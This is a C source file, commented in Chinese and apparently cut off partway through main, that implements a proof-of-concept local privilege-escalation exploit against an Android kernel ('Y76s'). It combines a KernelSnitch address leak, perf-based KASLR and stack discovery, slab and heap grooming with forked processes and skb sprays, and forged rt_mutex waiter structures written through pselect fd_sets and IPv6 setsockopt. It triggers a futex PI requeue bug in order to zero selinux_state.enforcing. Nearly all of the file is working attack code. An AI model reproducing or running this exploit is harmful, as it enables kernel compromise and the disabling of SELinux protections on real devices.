/* y76_poc.c — Y76s 端到端 PoC
 * 流程：KernelSnitch(0x380) → base=mm&~0x7fff → skb 喷溅 payload
 *      → EDEADLK → waiter 用 pselect 写 W 的 6 个字段 → sched_setattr 触发
 * 判据：链干净返回 ⇒ 设备不崩；payload 未落地 / 映射错 ⇒ 崩
 * 布局（Y76s）：W = bits+0x30 ⇒ W+0 = global word 6, W+0x38 = word 13
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <stdlib.h>
#include <sched.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <sys/select.h>
#include <sys/resource.h>
#include <sys/time.h>
#include <fcntl.h>
#include <signal.h>
#include <sys/wait.h>
#include <dirent.h>
#include <netinet/in.h>
#include <linux/futex.h>
#include <time.h>
#include "kernelsnitch/kernelsnitch.h"

#define NFDS        320
#define LOCK_OFF    0xef0
#define W0_OFF      0x2220
#define SKB_SEND    (32*1024*2)

static volatile uint32_t *f_target,*f_wait,*f_chain;

/* ===== perf 采样：算 waiter 线程的 stack_base，进而得到 W ===== */
#include <linux/perf_event.h>

/* ===== ipv6 greqs 载体（参考 4.14-GhostLock-Root 的 G3 stamp） =====
 * setsockopt(AF_INET6, IPPROTO_IPV6, 46=MCAST_JOIN_SOURCE_GROUP, buf, 264)
 * do_ipv6_setsockopt 把 264 字节拷到自己的栈帧 SP+0x30
 *   greqs = E - 0x270,  W = E - 0x1E0 = greqs + 0x90
 * 我们只关心"拷贝落点"，用 family=0 让它返回 -EADDRNOTAVAIL
 */
static int g_greqs_sock = -1;

static int greqs_setup(void) {
  g_greqs_sock = socket(AF_INET6, SOCK_DGRAM, 0);
  return g_greqs_sock;
}

/* 把 264 字节 payload 塞进 group_source_req 并通过 setsockopt 落到内核栈 */
static int greqs_stamp(const unsigned char *stamp264) {
  if (g_greqs_sock < 0) return -1;
  errno = 0;
  int rc = setsockopt(g_greqs_sock, IPPROTO_IPV6, 46 /* MCAST_JOIN_SOURCE_GROUP */,
                      stamp264, (socklen_t)264);
  /* 期望返回 -1 且 errno == EADDRNOTAVAIL */
  return (rc == 0) ? 0 : -errno;
}

#define HW_PAGES 64   /* perf ring 数据区页数（256KB） */
static uint64_t g_ips[512]; static int g_nips = 0;
static uint64_t g_sel = 0;
static uint64_t g_dwin = 0;    /* scratch 线程的窗口：dummy + fake_lock 备选 */
static uint64_t g_child = 0;   /* .bss 地址：byte1=0 ⇒ enforcing=0；[+0x10]=0 ⇒ rb_next 不乱走 */   /* ★ selinux_state.enforcing 运行时地址 */
static uint32_t g_minor = 0;       /* 伪造的 minor 号 */
static int g_perf_fd = -1;
static void *g_perf_ring = MAP_FAILED;
static volatile struct perf_event_mmap_page *g_perf_mp;
static unsigned char *g_perf_base;
static uint64_t g_perf_mask;
static uint64_t g_perf_tail;

static int perf_setup(int tid) {
  struct perf_event_attr a;
  int pgsz;
  memset(&a, 0, sizeof a);
  a.size = sizeof a;
  a.type = PERF_TYPE_SOFTWARE;
  a.config = PERF_COUNT_SW_CPU_CLOCK;
  a.sample_period = 10000;
  a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
  a.sample_regs_intr = (1ULL << 31) | (1ULL << 32);
  a.exclude_kernel = 0;
  a.watermark = 1;
  a.wakeup_watermark = 1;
  g_perf_fd = (int)syscall(__NR_perf_event_open, &a, (pid_t)tid, -1, -1, 0);
  if (g_perf_fd < 0) return -1;
  pgsz = (int)sysconf(_SC_PAGESIZE);
  g_perf_ring = mmap(NULL, (size_t)(1+HW_PAGES)*pgsz, PROT_READ|PROT_WRITE, MAP_SHARED, g_perf_fd, 0);
  if (g_perf_ring == MAP_FAILED) return -1;
  g_perf_mp = (volatile struct perf_event_mmap_page *)g_perf_ring;
  g_perf_base = (unsigned char *)g_perf_ring + pgsz;
  g_perf_mask = (uint64_t)(HW_PAGES*pgsz - 1);
  g_perf_tail = 0;
  return 0;
}

/* 从 ring 里找 waiter_tid 的内核样本，返回 stack_base；失败返回 0 */
static uint64_t perf_stack_base(int tid) {
  uint64_t head;
  int rounds;
  int pgsz = (int)sysconf(_SC_PAGESIZE);
  int self_pid = (int)getpid();
  int dbg_total = 0, dbg_kern = 0;
  (void)pgsz;
  uint32_t dbg_tids[8]; int dbg_cnt[8]; int dbg_nt = 0;
  int found = 0; uint64_t found_sp = 0;
  if (g_perf_fd < 0) return 0;
  for (rounds = 0; rounds < 4000; rounds++) {
    uint64_t off, first;
    unsigned char rec[64];
    struct { uint32_t type; uint16_t misc; uint16_t size; } h;
    uint64_t ip, tidw, abi, sp;
    if ((rounds & 15) != 0) { continue; }
    __sync_synchronize();
    head = g_perf_mp->data_head;
    __sync_synchronize();
    while (g_perf_tail != head) {
      off = g_perf_tail & g_perf_mask;
      first = (uint64_t)(HW_PAGES*pgsz) - off;
      if (first > sizeof(rec)) first = sizeof(rec);
      memcpy(rec, g_perf_base + off, first);
      if (first < sizeof(rec)) memcpy(rec + first, g_perf_base, sizeof(rec) - first);
      memcpy(&h, rec, sizeof h);
      if (h.size < 8 || h.size > sizeof(rec)) break;
      if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
        memcpy(&ip,  rec + 8, 8);
        memcpy(&tidw, rec + 16, 8);
        memcpy(&abi, rec + 24, 8);
        memcpy(&sp,  rec + 32, 8);
        /* tidw = (tid << 32) | pid —— 与参考一致 */
        if (abi == 2) {
          uint32_t lo = (uint32_t)(tidw & 0xFFFFFFFFu);
          int q;
          dbg_kern++;
          if (g_nips < 512 && sp >= 0xFFFFFF8000000000ULL) g_ips[g_nips++] = ip;
          for (q = 0; q < dbg_nt; q++) if (dbg_tids[q] == lo) { dbg_cnt[q]++; break; }
          if (q == dbg_nt && dbg_nt < 8) { dbg_tids[dbg_nt] = lo; dbg_cnt[dbg_nt] = 1; dbg_nt++; }
        }
        dbg_total++;
        if (abi == 2 && sp >= 0xFFFFFF8000000000ULL &&
            (uint32_t)(tidw & 0xFFFFFFFFu) == (uint32_t)self_pid &&
            (uint32_t)(tidw >> 32) == (uint32_t)tid) {
          if (!found_sp) found_sp = sp;              /* 第一个样本的 SP */
          if (g_nips < 512) g_ips[g_nips++] = ip;    /* ★ 收集所有 IP */
          found = 1;
        }
      }
      g_perf_tail += h.size;
      g_perf_mp->data_tail = g_perf_tail;
    }
  }
  { int q;
    printf("PERFDBG pid=%d want_tid=%d total=%d kern=%d n_tids=%d\n",
           self_pid, tid, dbg_total, dbg_kern, dbg_nt);
    for (q = 0; q < dbg_nt; q++)
      printf("PERFDBG   tid=%u count=%d\n", dbg_tids[q], dbg_cnt[q]);
    fflush(stdout);
  }
  return found ? (found_sp & ~0x3FFFULL) : 0;
}

static uint64_t g_W = 0;   /* perf 测出的 rt_mutex_waiter 绝对地址 */
static int g_bitshift = 0;   /* 补偿 bits 与 W-0x30 的偏差（word 计） */
static volatile int waiter_ready, owner_started, waiter_waiting, done_edeadlk, waiter_tid, owner_tid, forged, armed, waiter_sampled;
static int g_timeout_ms = 3000;
static int g_delay_us  = 0;
static uint64_t base, fake_lock, fake_w0;
static int sv[2];

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}
struct sched_attr_k { uint32_t size, sched_policy; uint64_t sched_flags; int32_t sched_nice; uint32_t sched_priority; uint64_t r,d,p; };

static void put_gword(fd_set *in, fd_set *out, fd_set *ex, int w, uint64_t value){
  int base_bit = w*64, set = base_bit/NFDS, bit = base_bit%NFDS;
  for (int i=0;i<64;i++){
    if (!((value>>i)&1ULL)) continue;
    int b=bit+i; if (b>=NFDS) break;
    if (set==0) FD_SET(b,in); else if (set==1) FD_SET(b,out); else FD_SET(b,ex);
  }
}
#ifndef MMSZ
#define MMSZ 0x380
#endif
static int g_word = 9;
static int g_lo = 0, g_hi = 14;
static int g_pipe[2] = {-1,-1};

static void perf_close(void) {
  if (g_perf_ring && g_perf_ring != MAP_FAILED) {
    munmap(g_perf_ring, (size_t)(1+HW_PAGES)*4096); g_perf_ring = MAP_FAILED;
  }
  if (g_perf_fd >= 0) { close(g_perf_fd); g_perf_fd = -1; }
  g_perf_mp = NULL; g_perf_base = NULL;
}

/* ===== 最小 scratch 线程：只提供 dummy waiter ===== */
struct sc_min { volatile int tid; volatile int cmd; volatile uint64_t win; volatile int ready; };
static struct sc_min g_scm;
static uint64_t g_perf_mtx_dummy;

static void park_min(void) {
  fd_set in,out,ex; FD_ZERO(&in);FD_ZERO(&out);FD_ZERO(&ex);
  uint64_t cb = 0, T = 0, R = 0, PC = 0;
  (void)cb;(void)T;(void)R;(void)PC;
  { uint64_t w[15]; memset(w,0,sizeof w);
    w[1] = g_dwin + 0x20;   /* rb_node     = dummy */
    w[2] = g_dwin + 0x20;   /* rb_leftmost = dummy */
    w[4] = 1;               /* dummy.parent_color */
    w[11]= g_dwin + 0x00;   /* dummy.lock  = fake_lock */
    for (int i=0;i<15;i++) if (w[i]) put_gword(&in,&out,&ex,i,w[i]);
  }
  int hiw = fcntl(0, F_DUPFD, NFDS + 32);
  if (hiw >= 0) {
    for (int fd = 3; fd < NFDS; fd++)
      if (FD_ISSET(fd,&in)||FD_ISSET(fd,&out)||FD_ISSET(fd,&ex)) dup2(g_pipe[0], fd);
    close(hiw);
  }
  int rfd = dup2(g_pipe[0], NFDS - 1);
  if (rfd >= 0) FD_SET(NFDS - 1, &ex);
  syscall(SYS_pselect6, NFDS, &in,&out,&ex, NULL, NULL);
}

static void *scratch_min(void *x) {
  (void)x;
  g_scm.tid = (int)syscall(SYS_gettid);
  g_scm.ready = 1;
  while (g_scm.cmd != 1) usleep(1000);
  { int fw = 0x1234; for (int k=0;k<30000;k++) syscall(SYS_futex,&fw,0,0x9999,NULL,NULL,0); }
  g_scm.cmd = 3;
  while (g_scm.cmd != 2) usleep(1000);
  park_min();
  return NULL;
}

static void pselect_forge(void){
  /* 关键：pselect 必须阻塞（管道无数据），让栈帧一直保留 */
  fd_set in,out,ex; FD_ZERO(&in);FD_ZERO(&out);FD_ZERO(&ex);
  /* 权威映射：bits = W-0x30；word w ↔ W + (w-6)*8
   *   6 → W+0x00  7 → W+0x08  8 → W+0x10
   *  12 → W+0x30 13 → W+0x38 14 → W+0x40 */
  /* ★ 完整布局（copy_base = 0x00；T = copy_base；F@0x78；waiter@0x30）
   *   put_gword(w) → bits + w*8 = copy_base + w*8
   *
   *   0x00 T.owner       = 0
   *   0x08 T.llseek      = 0
   *   0x10 fake_lock.rb_leftmost = g_W   (= T.read，从不调用)
   *   0x18 T.write       = 0             (= fake_lock.owner)
   *   0x20 F.minor       = g_minor
   *   0x28 F.name        = 0
   *   0x30 waiter.parent_color = PC      (= T.iterate，从不调用)
   *   0x38 waiter.rb_right     = R       (= T.iterate_shared，从不调用)
   *   0x60 waiter.pi_tree      = 0       (= T.open = 0 ✓)
   *   0x68 waiter.lock         = fake_lock (= T.flush，不 close)
   *   0x70 waiter.prio         = 130     (= T.release，不 close)
   *   0x78 F.minor2      = g_minor       （真正被 misc_open 读的 minor）
   *   0x80 F.name2       = 0
   *   0x88 F.fops        = T = copy_base
   *   0x90 F.list.next   = PC
   */
  {
    uint64_t cb  = g_W - 0x30;         /* copy_base */
    uint64_t T   = cb;                 /* fops 表 */
    uint64_t R   = cb + 0x90;          /* F.list 的地址 */
    uint64_t PC  = g_sel - 8;    /* 父节点 */
    /* ★ 零写入变体：假节点两子皆 NULL ⇒ __rb_change_child(node, NULL, parent)
     *   ⇒ *(parent->rb_right) = 0 即 *(target) = 0，且不 deref 任何 child
     *   target = selinux_state.enforcing
     */
    uint64_t TGT = g_sel;
    printf("PTRWRITE target=%#llx parent=%#llx child=%#llx cb=%#llx\n",
           (unsigned long long)TGT, (unsigned long long)(TGT-8),
           (unsigned long long)g_child, (unsigned long long)cb);
    fflush(stdout);
    put_gword(&in,&out,&ex,  0+g_bitshift, 0);        /* fake_lock.wait_lock */
    put_gword(&in,&out,&ex,  1+g_bitshift, 0);        /* fake_lock.rb_node = 0 */
    put_gword(&in,&out,&ex,  2+g_bitshift, g_W);      /* rb_leftmost = 真 waiter（第130轮验证过的形态）*/
    put_gword(&in,&out,&ex,  3+g_bitshift, 0);        /* fake_lock.owner     */
    put_gword(&in,&out,&ex,  6+g_bitshift, TGT - 8);  /* waiter.parent_color */
    put_gword(&in,&out,&ex,  7+g_bitshift, g_child);     /* ★ rb_right = .bss 地址（写指针）*/
    put_gword(&in,&out,&ex,  8+g_bitshift, 0);        /* waiter.rb_left  = 0 */
    put_gword(&in,&out,&ex,  9+g_bitshift, 0);        /* pi_tree */
    put_gword(&in,&out,&ex, 10+g_bitshift, 0);
    put_gword(&in,&out,&ex, 11+g_bitshift, 0);
    put_gword(&in,&out,&ex, 12+g_bitshift, 0);        /* waiter.task  */
    put_gword(&in,&out,&ex, 13+g_bitshift, cb);       /* waiter.lock  */
    put_gword(&in,&out,&ex, 14+g_bitshift, 130);      /* waiter.prio  */
  }
  (void)g_lo; (void)g_hi;
  /* 抬高 max_fds 并把读端放到高 fd 上，再在 ex 里选它 → 阻塞 */
  int hi = fcntl(0, F_DUPFD, NFDS+16);
  /* 把所有被选中的 fd 都 dup2 到同一个空管道读端 → 全部"未就绪" → pselect 阻塞 */
  int hiw = fcntl(0, F_DUPFD, NFDS + 32);
  if (hiw >= 0) {
    for (int fd = 0; fd < NFDS; fd++)
      if (FD_ISSET(fd,&in) || FD_ISSET(fd,&out) || FD_ISSET(fd,&ex)) dup2(g_pipe[0], fd);
    close(hiw);
  }
  int rfd = dup2(g_pipe[0], NFDS - 1);
  if (rfd >= 0) { FD_SET(NFDS - 1, &ex); }
  /* ★ 同样：不能在 pselect 之前 printf */
  armed = 1;   /* ★ 即将进入 pselect */
  long prc = syscall(SYS_pselect6, NFDS, &in,&out,&ex, NULL, NULL);   /* NULL timeout → 阻塞 */
  printf("VER:BLK pselect returned ret=%ld errno=%d\n", prc, errno); fflush(stdout);
  if (hi>=0) close(hi);
}

/* ★ greqs 载体版的 forge：264 字节，fake_lock=greqs+0, waiter=greqs+0x90 */
static void greqs_forge(void) {
  static unsigned char st[264];
  uint64_t fl, wt;
  memset(st, 0, sizeof st);
  /* 先用 g_W 反推 greqs 基址：greqs = W - 0x90 */
  fl = g_W - 0x90;                 /* fake_lock */
  wt = g_W;                        /* waiter */
  *(uint64_t*)(st + 0x00) = 0;             /* fake_lock.wait_lock */
  *(uint64_t*)(st + 0x08) = wt;            /* fake_lock.rb_root = W */
  *(uint64_t*)(st + 0x10) = wt;            /* fake_lock.rb_leftmost = W */
  *(uint64_t*)(st + 0x18) = 0;             /* fake_lock.owner */
  *(uint64_t*)(st + 0x90 + 0x00) = 0;      /* waiter.tree.__rb_parent_color */
  *(uint64_t*)(st + 0x90 + 0x08) = 0;      /* waiter.tree.rb_right */
  *(uint64_t*)(st + 0x90 + 0x10) = 0;      /* waiter.tree.rb_left */
  *(uint64_t*)(st + 0x90 + 0x18) = 0;      /* waiter.pi_tree */
  *(uint64_t*)(st + 0x90 + 0x20) = 0;
  *(uint64_t*)(st + 0x90 + 0x28) = 0;
  *(uint64_t*)(st + 0x90 + 0x30) = 0;      /* waiter.task */
  *(uint64_t*)(st + 0x90 + 0x38) = fl;     /* waiter.lock = fake_lock */
  *(uint64_t*)(st + 0x90 + 0x40) = 120;    /* waiter.prio */
  {
    int r = greqs_stamp(st);
    printf("GREQS stamp fl=%#llx w=%#llx rc=%d\n",
           (unsigned long long)fl, (unsigned long long)wt, r);
    fflush(stdout);
  }
}


/* 用收集到的 IP 匹配已知静态函数，求 KASLR slide */
static uint64_t perf_compute_slide(void) {
  static const struct { uint64_t addr; uint64_t span; } kn[] = {
    { 0xffffff800955cd78ULL, 0x60  },  /* _raw_spin_trylock */
    { 0xffffff8008221eb4ULL, 0x200 },  /* mm_init */
    { 0xffffff8008321a8cULL, 0x300 },  /* do_futex */
    { 0xffffff8008484fc4ULL, 0x300 },  /* core_sys_select */
    { 0xffffff80082c3208ULL, 0x800 },  /* rt_mutex_adjust_prio_chain */
    { 0xffffff8008327304ULL, 0x300 },  /* futex_wait_queue_me */
    { 0xffffff8008323960ULL, 0x140 },  /* futex_wait */
    { 0xffffff8008485c34ULL, 0x100 },  /* SyS_pselect6 */
    { 0xffffff80083260d0ULL, 0x100 },  /* SyS_futex */
    { 0xffffff8008409970ULL, 0x200 },  /* vm_mmap_pgoff */
  };
  const int nk = (int)(sizeof(kn)/sizeof(kn[0]));
  uint64_t best = 0; int best_hits = 0; uint64_t s; int i, k;
  if (!g_nips) return 0;
  for (s = 0; s < 0x4000000000ULL; s += 0x200000ULL) {
    int hits = 0;
    for (i = 0; i < g_nips; i++) {
      for (k = 0; k < nk; k++) {
        uint64_t lo = kn[k].addr + s;
        if (g_ips[i] >= lo && g_ips[i] < lo + kn[k].span) { hits++; break; }
      }
    }
    if (hits > best_hits) { best_hits = hits; best = s; }
  }
  if (best_hits) printf("PERF slide=%#llx hits=%d/%d\n",
                        (unsigned long long)best, best_hits, g_nips);
  else printf("PERF slide: no match (%d ips)\n", g_nips);
  fflush(stdout);
  return best_hits ? best : 0;
}

static void *waiter_thread(void *x){
  (void)x;
  waiter_tid=gettid();
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec += g_timeout_ms/1000; ts.tv_nsec += (long)(g_timeout_ms%1000)*1000000L; if(ts.tv_nsec>=1000000000L){ts.tv_sec++;ts.tv_nsec-=1000000000L;}
  waiter_waiting=1;
  /* ★ 阻塞前产生一批内核样本，供 perf 采样 */
  /* ★ waiter 自己打开 perf（pid=0 表示"调用线程自己"），fd 在进程内共享 */
  if (perf_setup(0) != 0)
    printf("W: perf_setup(self) failed errno=%d\n", errno);
  else
    printf("W: perf attached to self tid=%d\n", waiter_tid);
  fflush(stdout);
  { int fw = 0x1234;
    for (int k = 0; k < 3000; k++)
      syscall(SYS_futex, &fw, 0 /*FUTEX_WAIT*/, 0x9999, NULL, NULL, 0); }
  waiter_sampled = 1;      /* ★ 告诉主线程：样本已产生，可以采样了 */
  printf("W: about to block (word=%d)\n", g_word); fflush(stdout);
  fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  /* ★ 绝不能在这里 printf：write() 的帧深会覆盖 W（W = X − 0x1e0） */
  while(!done_edeadlk){ for(volatile int i=0;i<20000;i++); }
  pselect_forge();
  forged=1;
  while(1){ for(volatile int i=0;i<20000;i++); }
  return NULL;
}
static void *owner_thread(void *x){
  (void)x;
  owner_tid=gettid();
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  return NULL;
}
unsigned long long ks_scan_lo = 0xffffffc000000000ULL;

static long meminfo_kb(const char *key) {
  FILE *f = fopen("/proc/meminfo", "r");
  if (!f) return -1;
  char line[256]; long v = -1; size_t kl = strlen(key);
  while (fgets(line, sizeof line, f)) {
    if (strncmp(line, key, kl) == 0 && line[kl] == ':') { sscanf(line + kl + 1, "%ld", &v); break; }
  }
  fclose(f);
  return v;
}
static long memfree_kb(void) {
  FILE *f = fopen("/proc/meminfo", "r");
  if (!f) return -1;
  char line[256]; long v = -1;
  while (fgets(line, sizeof line, f)) {
    if (strncmp(line, "MemFree:", 8) == 0) { sscanf(line + 8, "%ld", &v); break; }
  }
  fclose(f);
  return v;
}

static int g_order = 3;
unsigned long long ks_scan_hi = 0xffffffc400000000ULL;
static uint64_t g_win_lo = 0xffffffdc80000000ULL;
static uint64_t g_win_hi = 0xffffffdf7ffff000ULL;
int main(int argc, char **argv){
  { int lf = open("/data/local/tmp/sel.log", O_WRONLY|O_CREAT|O_TRUNC|O_SYNC, 0644);
    if (lf >= 0) { dup2(lf, 1); dup2(lf, 2); close(lf); } }
  setvbuf(stdout, NULL, _IONBF, 0);

  if (argc >= 3) { g_win_lo = strtoull(argv[1],0,0); g_win_hi = strtoull(argv[2],0,0); }
  { const char *a=getenv("KS_SCAN_LO"), *b=getenv("KS_SCAN_HI");
    if (a) ks_scan_lo=strtoull(a,0,0); if (b) ks_scan_hi=strtoull(b,0,0); }
  { const char *o=getenv("KS_ORDER"); if (o) g_order=atoi(o);
    const char *bs=getenv("KS_BITSHIFT"); if (bs) g_bitshift=atoi(bs); }
  printf("WIN: 0x%llx - 0x%llx\n",(unsigned long long)g_win_lo,(unsigned long long)g_win_hi); fflush(stdout);
  setvbuf(stdout,NULL,_IONBF,0);
  if (argc > 1) g_lo = atoi(argv[1]);
  if (argc > 2) g_hi = atoi(argv[2]);
  if (argc > 2) g_delay_us  = atoi(argv[2]);
  printf("VER:SW2 word=%d\n", g_word); fflush(stdout);
  socketpair(AF_UNIX,SOCK_DGRAM,0,sv);
  if (pipe(g_pipe) != 0) { perror("pipe"); return 1; }
  /* ★ 页塑造：fork N 个子进程并用 /proc/<pid>/mem 钉住它们的 mm（mmgrab） */
  {
    int nfork = 0, pinned = 0;
    for (int i = 0; i < nfork; i++) {
      pid_t c = fork();
      if (c == 0) { for (;;) pause(); }        /* 子进程常驻 */
      if (c < 0) break;
      char path[64]; snprintf(path, sizeof path, "/proc/%d/mem", (int)c);
      int fd = open(path, O_RDONLY);
      if (fd >= 0) pinned++;
    }
    printf("VER:GROOM forked=%d pinned=%d\n", nfork, pinned); fflush(stdout);
  }
  printf("SKIP-LEAK (minimal experiment needs no mm)\n"); fflush(stdout);
  goto have_page;
  /* ===== 按参考的顺序：子进程做碰撞检测 → 父进程 bruteforce → close 释放 → skb 回收 ===== */
  size_t mm = (size_t)-1;
  {
    /* ★ 按参考：先创建大量子进程填满 mm_struct slab，再成批释放 */
    enum { NOBJ = 0x8000 / MMSZ, NFILL = NOBJ * 32 };
    static pid_t fill_pid[NFILL];
    static int fill_fd[NFILL];
    int nfill = 0;
    for (int i = 0; i < NFILL/2; i++) {
      pid_t c = fork();
      if (c == 0) { for (;;) pause(); }
      if (c < 0) break;
      char pp[64]; snprintf(pp, sizeof pp, "/proc/%d/mem", (int)c);
      int fd = open(pp, O_RDONLY);
      if (fd < 0) { kill(c, SIGKILL); break; }
      fill_pid[nfill] = c; fill_fd[nfill] = fd; nfill++;
    }
    printf("FILL(pre) n=%d objs=%d MemFree=%ld\n", nfill, NOBJ, memfree_kb()); fflush(stdout);

    struct kernelsnitch_shared_state *ks =
        kernelsnitch_setup(MMSZ, (size_t)g_order, (size_t)(sysconf(_SC_NPROCESSORS_ONLN)), 4, 0, 0);
    pid_t lc = fork();
    if (lc == 0) { kernelsnitch_find_collisions(ks); _exit(0); }
    char pmpath[64]; snprintf(pmpath, sizeof pmpath, "/proc/%d/mem", (int)lc);
    int memfd_leak = open(pmpath, O_RDONLY);
    int st; waitpid(lc, &st, 0);
    printf("LEAKCHILD pid=%d memfd=%d\\n", (int)lc, memfd_leak); fflush(stdout);
    /* 先填一半后再 fork 泄漏子进程，这里补另一半 */
    for (int i = 0; i < NFILL/2 && nfill < NFILL; i++) {
      pid_t c2 = fork();
      if (c2 == 0) { for (;;) pause(); }
      if (c2 < 0) break;
      char pp2[64]; snprintf(pp2, sizeof pp2, "/proc/%d/mem", (int)c2);
      int fd2 = open(pp2, O_RDONLY);
      if (fd2 < 0) { kill(c2, SIGKILL); break; }
      fill_pid[nfill] = c2; fill_fd[nfill] = fd2; nfill++;
    }
    printf("FILL(total)=%d MemFree=%ld Slab=%ld\n", nfill, memfree_kb(), meminfo_kb("Slab")); fflush(stdout);

    if (kernelsnitch_found_collisions(ks)) {
      /* 参考做的大小重试 */
      static const size_t try_sz[] = { 0x380, 0x378, 0x388, 0x370, 0x390,
                                       0x398, 0x3a0, 0x3a8, 0x3b0, 0x3b8,
                                       0x3c0, 0x3c8, 0x3d0, 0x3e0, 0x3f0, 0x400 };
      for (size_t si = 0; si < sizeof(try_sz)/sizeof(try_sz[0]) && mm == (size_t)-1; si++) {
        ks->mm_struct = (size_t)-1;
        ks->found = 0;
        ks->mm_struct_sz = try_sz[si];
        kernelsnitch_bruteforce(ks);
        size_t cand = ks->mm_struct;
        printf("KS sz=0x%zx mm=0x%zx", try_sz[si], cand);
        int aligned = (cand != (size_t)-1) && ((cand & (((uint64_t)1 << (12 + g_order)) - 1)) % try_sz[si]) == 0;
        int inmap   = (cand != (size_t)-1) && (cand >= g_win_lo) && (cand < g_win_hi);
        if (aligned && inmap) { mm = cand; printf("  ACCEPT\n"); }
        else printf("  reject (al=%d in=%d)\n", aligned, inmap);
        fflush(stdout);
      }
    } else {
      printf("collisions failed\\n"); fflush(stdout);
    }
    kernelsnitch_cleanup(ks);

    if (mm != (size_t)-1) {
      base = ((uint64_t)mm) & ~(((uint64_t)1 << (12 + g_order)) - 1);
      /* ---- 构造 skb payload ---- */
      static char skb[0x8000];
      memset(skb, 0x41, sizeof skb);
      uint64_t pl = base;                     /* payload_base = 页起始（delta=0） */
      { const char *ma = getenv("KS_MMADD");
        if (ma) { fake_lock = (uint64_t)mm + (uint64_t)strtoull(ma,0,0);
                  fake_w0   = fake_lock; }
        else    { fake_lock = pl + LOCK_OFF; fake_w0 = fake_lock; } }
      /* fake_w0 已在上面设为 fake_lock（自指）*/
      *(uint64_t*)(skb + LOCK_OFF + 0x00) = 0;              /* wait_lock */
      *(uint64_t*)(skb + LOCK_OFF + 0x08) = fake_lock;      /* rb_root */
      *(uint64_t*)(skb + LOCK_OFF + 0x10) = fake_lock;      /* rb_leftmost → 自指 */
      *(uint64_t*)(skb + LOCK_OFF + 0x18) = 0;              /* owner */
      /* ★ 自指结构：fake_w0 == fake_lock，一个 0x48 字节区域同时充当 lock 和 waiter
       *   +0x00 = 0          wait_lock（trylock）
       *   +0x08 = fake_lock  rb_root
       *   +0x10 = fake_lock  rb_leftmost  → 指向自己
       *   +0x18 = 0          owner
       *   +0x38 = fake_lock  waiter->lock == lock  ← 条件 3 自动成立
       *   +0x40 = 1000       prio
       */
      *(uint64_t*)(skb + LOCK_OFF + 0x38) = fake_lock;
      *(uint64_t*)(skb + LOCK_OFF + 0x40) = 1000;

      /* ---- 成批释放所有填充对象 ---- */
      {   /* 统计 kill+wait 之前仍存活的子进程数 */
          int alive = 0;
          for (int i = 0; i < nfill; i++) {
            char pb[64]; snprintf(pb, sizeof pb, "/proc/%d/stat", (int)fill_pid[i]);
            if (access(pb, F_OK) == 0) alive++;
          }
          printf("ALIVE_BEFORE=%d/%d\n", alive, nfill); fflush(stdout);
      }
      int kill_ok = 0, wait_ok = 0;
      for (int i = 0; i < nfill; i++) {
        close(fill_fd[i]);
        if (kill(fill_pid[i], SIGKILL) == 0) kill_ok++;
      }
      for (int i = 0; i < nfill; i++) {
        int st; if (waitpid(fill_pid[i], &st, 0) == fill_pid[i]) wait_ok++;
      }
      {   int alive = 0;
          for (int i = 0; i < nfill; i++) {
            char pb[64]; snprintf(pb, sizeof pb, "/proc/%d/stat", (int)fill_pid[i]);
            if (access(pb, F_OK) == 0) alive++;
          }
          printf("ALIVE_AFTER=%d/%d kill_ok=%d wait_ok=%d\n", alive, nfill, kill_ok, wait_ok);
          fflush(stdout);
      }
      printf("RELEASED fill=%d MemFree=%ld Slab=%ld\n", nfill, memfree_kb(), meminfo_kb("Slab")); fflush(stdout);

      /* ---- ★ 绑核：SLUB per-CPU 缓存与 buddy PCP 都是按 CPU 分的，
       *      释放与申请必须在同一个 CPU 上 ---- */
      { cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(0, &cs);
        sched_setaffinity(0, sizeof cs, &cs); }
      printf("PINNED cpu0 MemFree=%ld\n", memfree_kb()); fflush(stdout);

      /* ---- pcp shaping ---- */
      int pcp[2]; socketpair(AF_UNIX, SOCK_STREAM, 0, pcp);
      send(pcp[0], skb, sizeof skb, 0);
      for (int i=0;i<4;i++) sched_yield();

      /* ---- 释放被泄漏的 mm ---- */
      /* ★★★ 先把所有 socket 建好（这一步很慢），再 close(memfd_leak)，
       *       让"释放 → 分配"的窗口压到最小 */
      enum { NSOCK = 32, NSEND = 16 };
      static int rvs[NSOCK][2];
      int sndbuf = 1<<20;
      for (int k = 0; k < NSOCK; k++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, rvs[k]) != 0) { rvs[k][0]=rvs[k][1]=-1; continue; }
        setsockopt(rvs[k][0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof sndbuf);
      }
      printf("SOCKETS_READY Slab=%ld\n", meminfo_kb("Slab")); fflush(stdout);

      if (memfd_leak >= 0) { close(memfd_leak);
        printf("AFTER_CLOSE_LEAK Slab=%ld\n", meminfo_kb("Slab")); fflush(stdout); }
      close(pcp[0]); close(pcp[1]);

      /* ---- 回收：紧贴着释放，不做任何 yield ---- */
      int sent_tot = 0, partial = 0; ssize_t min_sent = -1, max_sent = 0;
      for (int k = 0; k < NSOCK; k++) {
        if (rvs[k][0] < 0) continue;
        for (int i = 0; i < NSEND; i++) {
          ssize_t sr = send(rvs[k][0], skb, sizeof skb, MSG_DONTWAIT);
          if (sr == (ssize_t)sizeof skb) { sent_tot++; if (min_sent < 0 || sr < min_sent) min_sent = sr; }
          else { if (sr > 0) { partial++; if (max_sent < sr) max_sent = sr; } break; }
        }
      }
